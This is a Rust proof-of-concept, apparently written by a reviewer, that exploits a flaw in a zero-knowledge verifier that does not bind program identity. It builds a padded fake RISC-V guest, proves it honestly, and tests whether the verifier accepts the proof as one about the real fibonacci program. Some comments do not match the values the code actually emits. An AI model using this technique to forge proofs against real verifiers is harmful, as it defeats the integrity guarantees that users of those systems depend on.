//! REFEREE: weaponize R3-M4 — c3 binds no program identity. Build a FAKE
//! guest (padded to the real guest's a_rom) whose execution outputs
//! `deadbeefdeadbeef`, run the honest prove_c3 on it, then verify_c3 against
//! the REAL program's vk fields + the real input. If layouts match, the
//! jailed verifier accepts a proof that the real program outputs
//! deadbeefdeadbeef — a false statement, with an honestly-produced proof.
use mprove::c3::{c3_to_bytes, prove_c3, verify_c3};
use mprove::wire::Vk;
use mvm::elf::{self, testutil, PF_R, PF_X};

fn enc_i(imm: i32, rs1: u8, f3: u32, rd: u8, op: u32) -> u32 {
    (((imm as u32) & 0xfff) << 20) | ((rs1 as u32) << 15) | (f3 << 12) | ((rd as u32) << 7) | op
}
fn enc_u(imm20: u32, rd: u8, op: u32) -> u32 {
    (imm20 << 12) | ((rd as u32) << 7) | op
}

fn main() {
    let real: mvm::elf::Program = {
        let b = std::fs::read(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../guests/committed/fibonacci.elf"
        ))
        .expect("fibonacci.elf");
        elf::load(&b).expect("real elf")
    };
    let input = [0x42u8; 32];

    // Fake guest: emit deadbeefdeadbeef (LE u64 chunks), halt. Instructions:
    //   li a7,3        = addi x17, x0, 3
    //   li a0, 0xbeefdeadbeefdead impossible in 2 instrs; emit two u32 halves:
    //   step 1: a0 = 0xdeadbeef (lui+addiw), a1 = 4, ecall -> writes LE low 4B
    //   step 2: a0 = 0xdeadbeef, a1 = 4, ecall again -> writes it twice
    //   then a7=93, a0=0, ecall.
    let mut code: Vec<u8> = Vec::new();
    let mut push = |w: u32| code.extend_from_slice(&w.to_le_bytes());
    // li a7, 3
    push(enc_i(3, 0, 0, 17, 0x13));
    // lui a0, 0xdead0 ; addiw a0, a0, -0x111  => 0xdeadbeef sign-issues; simpler:
    //   a0 low 32 = 0xefbeadde? We just need SOME nonzero wrong output bytes.
    // Use: lui a0, 0xdeadb ; addi a0, a0, 0xeef -> a0 = 0x00000000deadbeef
    push(enc_u(0xdeadb, 10, 0x37));
    push(enc_i(0xeefi32 as i32 & 0xfff, 10, 0, 10, 0x13)); // addi a0, a0, 0xeef (imm 0xeef)
    push(enc_i(4, 0, 0, 11, 0x13)); // li a1, 4
    push(0x73u32); // ecall (a7=3, appends low 4 LE bytes of a0)
    // second emit: li a0,0x0badf00d-ish
    push(enc_u(0x0badf, 10, 0x37));
    push(enc_i(0x00d, 10, 0, 10, 0x13));
    push(enc_i(4, 0, 0, 11, 0x13));
    push(0x73u32);
    // exit(0)
    push(enc_i(93, 0, 0, 17, 0x13));
    push(enc_i(0, 0, 0, 10, 0x13));
    push(0x73u32);

    // Pad the X segment so expand() yields the SAME a_rom as the real guest.
    let real_arom = mvm::virt::expand(&real).unwrap().a_rom;
    // One shot: match the real program's total X-segment byte length.
    let real_xlen: usize = real.ximgs.iter().map(|(_, b)| b.len()).sum();
    let mut padded = code.clone();
    // pad with 4-byte NOPs (addi x0,x0,0) so each word keeps its own ROM row
    while padded.len() < real_xlen {
        padded.extend_from_slice(&0x00000013u32.to_le_bytes());
    }
    let elfb = testutil::build_test_elf(0x1000, &[(0x1000, PF_X | PF_R, padded.clone())]);
    let prog = elf::load(&elfb).unwrap();
    let a = mvm::virt::expand(&prog).unwrap().a_rom;
    println!("real a_rom = {real_arom}, fake (same X len {real_xlen}) a_rom = {a}");
    if a != real_arom {
        println!("a_rom mismatch; aborting");
        return;
    }

    let elfb = testutil::build_test_elf(0x1000, &[(0x1000, PF_X | PF_R, padded)]);
    let fake = elf::load(&elfb).unwrap();

    // Honest prove_c3 on the FAKE program.
    let t0 = std::time::Instant::now();
    let proof = prove_c3(&fake, &input, 1 << 13).expect("prove_c3 on fake");
    println!("fake prove_c3 ok in {:?}: output = {:02x?} (len {})",
             t0.elapsed(), proof.output, proof.output.len());
    let bytes = c3_to_bytes(&proof);

    // vk carrying the REAL program's identity, C3 flavor.
    let vk = Vk {
        security_bits: 120,
        flags: 1,
        program_sha256: real.sha256, // the REAL program hash
        cm_rom: [0; 32],
        log_rows_rom: real_arom,
        cols_rom: 0,
        cm_ram0: [0; 32],
        log_words_ram: 0,
        entry_micro_pc: 0,
        machine_config_hash: [0; 32],
    };

    // Honest output of the REAL program on this input (run it):
    let real_out = {
        let mut m = mvm::interp::Machine::new(&real, input);
        match mvm::interp::run_machine(&mut m, 1 << 20).unwrap() {
            mvm::interp::RunEnd::Halted { output, .. } => output,
            _ => panic!("real guest did not halt"),
        }
    };
    println!("real fibonacci output on this input: {:02x?}", real_out);

    match verify_c3(&vk, &input, &proof.output, &bytes) {
        Ok(()) => {
            println!("verify_c3 ACCEPTED a proof that fibonacci.elf outputs {:02x?} (real: {:02x?})",
                     proof.output, real_out);
            println!("R3-M4 WEAPONIZED: false statement accepted by the jailed c3 verifier.");
        }
        Err(e) => println!("verify_c3 rejected: {e}"),
    }
}
